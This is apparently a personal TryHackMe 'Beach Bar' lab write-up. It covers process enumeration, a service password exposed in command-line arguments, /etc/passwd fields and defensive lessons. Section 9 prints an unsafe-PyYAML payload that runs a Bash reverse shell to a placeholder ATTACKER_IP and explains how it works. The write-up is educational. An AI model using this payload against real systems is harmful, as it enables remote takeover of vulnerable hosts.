# TryHackMe — Beach Bar

**Status:** Completed  
**Date worked:** 30 November 2026  
**Platform:** TryHackMe  
**Focus:** Linux process enumeration, exposed command-line credentials, user information and privilege escalation

> These notes describe my authorised TryHackMe lab work. I have redacted the discovered password and any room answers. The exact command used at the final root-authentication step was not recorded, so I am not guessing it here.

## 1. Process enumeration

I was logged in as the `bartender` user and looked for the jukebox service:

```bash
ps aux | grep "jukebox"
```

The output showed a Python process running as `root`:

```text
root  617  ... /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass <REDACTED> --bitrate 320k
```

What the important parts mean:

- `root`: the process owner. The service was running with root privileges.
- `617`: the process ID (PID) shown during my session. PIDs can change after a restart.
- `/opt/beach-bar/venv/bin/python`: Python interpreter inside the application's virtual environment.
- `/opt/beach-bar/jukeboxd/jukeboxd.py`: the jukebox service script.
- `--stream-pass <REDACTED>`: a password supplied to the application as a command-line argument.
- `--bitrate 320k`: a configuration argument for the stream bitrate.

The second line containing `grep --color=auto jukebox` was my own search command. It appeared because its command line also contained the word `jukebox`.

## 2. Why the password was visible

When a program is started with command-line arguments, Linux exposes the process argument list through the `/proc` virtual filesystem, subject to the system's process-inspection permissions.

For this process, I could inspect:

```bash
cat /proc/617/cmdline | tr '\0' ' '
```

- `/proc/617/cmdline` contains the argument list for PID 617.
- The arguments are separated by NUL bytes rather than ordinary spaces.
- `tr '\0' ' '` replaces those NUL bytes with spaces so the output is readable.

A more convenient process listing for future enumeration is:

```bash
ps auxww
```

The `ww` option asks `ps` not to truncate wide command lines.

**Security lesson:** Passing a secret directly as a command-line argument can expose it to users who are allowed to inspect that process. A service password should not be placed in process arguments when a safer secret-handling method is available.

The value I found was the jukebox application's `--stream-pass` value. Finding it in the process list did not, by itself, prove it was the root account password. In this room I later used the discovered credential during the root-access step and obtained root, but I did not record the exact authentication command. I should verify and document that command if I revisit the room.

## 3. Understanding the process details

Useful commands I practised or reviewed:

```bash
# Search for the jukebox process
ps aux | grep "jukebox"

# Show full command lines
ps auxww

# Inspect one process's command-line arguments
cat /proc/617/cmdline | tr '\0' ' '

# Show details for a process
ps -fp 617

# Inspect the script's permissions and ownership
ls -l /opt/beach-bar/jukeboxd/jukeboxd.py
stat /opt/beach-bar/jukeboxd/jukeboxd.py

# Inspect the application directory
ls -la /opt/beach-bar/jukeboxd/
```

The PID `617` is only the PID from my observed session. I must find the current PID before using a `/proc/<PID>/...` path on another run.

## 4. Reading the passwd entry

I also looked at this account entry:

```text
root:x:0:0:root:/root:/bin/bash
```

The fields in `/etc/passwd` are colon-separated:

| Field | Value | Meaning |
|---|---|---|
| Username | `root` | Account name |
| Password marker | `x` | Password hash is normally stored in `/etc/shadow` |
| UID | `0` | Root user ID |
| GID | `0` | Primary group ID |
| Comment | `root` | Account description field |
| Home | `/root` | Home directory |
| Shell | `/bin/bash` | Login shell |

UID 0 identifies the superuser account. The `x` is not the actual password.

## 5. Root access and verification

I successfully obtained root access in the room using the credential I had discovered. The terminal display was blank afterwards, which initially made me think the shell had hung. A blank or unusual prompt is not enough to determine whether a shell is working or which user it belongs to.

When checking a shell, use:

```bash
whoami
id
pwd
```

A root session should report `root` from `whoami` and UID 0 from `id`.

I am not including the password, flags or any other room answers in this public note.

## 6. Related concept I reviewed: unsafe YAML deserialization

While studying this room, I also asked about this Python/PyYAML tag:

```yaml
!!python/object/apply:os.system
```

With an unsafe YAML loader, Python-specific YAML tags can cause functions such as `os.system()` to be invoked while loading attacker-controlled YAML. This can result in command execution.

This is a related concept I studied, but I have not confirmed from my notes that YAML deserialization was the exact path used for the root access in this room.

For normal untrusted YAML data, use a safe loader such as:

```python
yaml.safe_load(data)
```

## 7. What I learned

1. `ps aux` is useful for discovering processes running under other accounts, including root-owned services.
2. `ps auxww` can reveal full command lines that may be truncated in ordinary output.
3. Linux exposes process arguments through `/proc/<PID>/cmdline`.
4. Credentials passed as command-line arguments may be visible to users with sufficient process-inspection permissions.
5. A root-owned process does not automatically give my current account root privileges.
6. A discovered service password is not automatically the root password; I need to identify what service it belongs to and verify how it is accepted.
7. `/etc/passwd` stores account metadata, while password hashes are normally kept in `/etc/shadow`.
8. I should verify privilege level with `whoami` and `id`, rather than judging by the appearance of the terminal.

## 8. Defensive takeaways

- Avoid passing passwords and other secrets in command-line arguments.
- Use a secrets manager or a configuration mechanism with strict file permissions.
- Restrict access to process information where appropriate, while understanding that this is not a substitute for safe secret handling.
- Run services with the least privileges they need; a jukebox service should not need root unless there is a specific, justified requirement.
- Rotate any credential that may have been exposed in process arguments.
- Monitor service processes and investigate unexpected root-owned applications.

**Scope reminder:** These enumeration and testing steps were performed in the authorised TryHackMe Beach Bar environment.


## 9. Related concept: Python YAML command execution and Bash reverse shells

I also studied this example of a Python-specific YAML tag:

```yaml
!!python/object/apply:os.system
- "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1'"
```

This is an educational example for an authorised lab. Replace the placeholders only in a controlled environment. It is a separate concept I reviewed; I have **not** confirmed that this exact payload was used to exploit Beach Bar.

### How it works

1. **`!!python/object/apply:os.system`** — A PyYAML Python-specific tag that can request a function call during deserialization. With an unsafe loader, it can invoke `os.system()`. This is why untrusted YAML must not be loaded with unsafe Python object constructors.
2. **`bash -c '...'`** — Starts Bash and tells it to execute the command string that follows.
3. **`bash -i`** — Requests an interactive Bash shell.
4. **`/dev/tcp/ATTACKER_IP/ATTACKER_PORT`** — A Bash redirection feature that attempts to open a TCP connection to the specified host and port. It is not an ordinary file on disk.
5. **`>&`** — Redirects standard output (file descriptor 1) and standard error (file descriptor 2) to the TCP connection.
6. **`0>&1`** — Redirects standard input (file descriptor 0) to the same destination as standard output, so input and output can travel over the connection.

### File descriptors refresher

| File descriptor | Name | Purpose |
|---|---|---|
| `0` | stdin | Input to the process |
| `1` | stdout | Normal output |
| `2` | stderr | Error output |

### Reverse shell vs bind shell

- **Reverse shell:** The target machine initiates an outbound connection to the listener controlled by the tester.
- **Bind shell:** The target machine opens a listening port, and the tester connects to that port.

The example above is a reverse-shell pattern because the Bash process on the target initiates the TCP connection to the supplied address and port.

### Defensive lessons

- Use `yaml.safe_load()` for untrusted YAML data. Avoid unsafe loaders that can construct arbitrary Python objects.
- Keep Python packages and application dependencies updated.
- Restrict unnecessary outbound network connections and monitor unusual processes and network activity.
- Run applications with least privilege; command execution in a privileged process can have serious consequences.

**Important:** The YAML tag and reverse-shell command are two parts of the example: unsafe deserialization can trigger the function call, and the shell command is what `os.system()` is asked to execute. The payload only works if the application actually uses a vulnerable unsafe loader and the network path permits the connection.
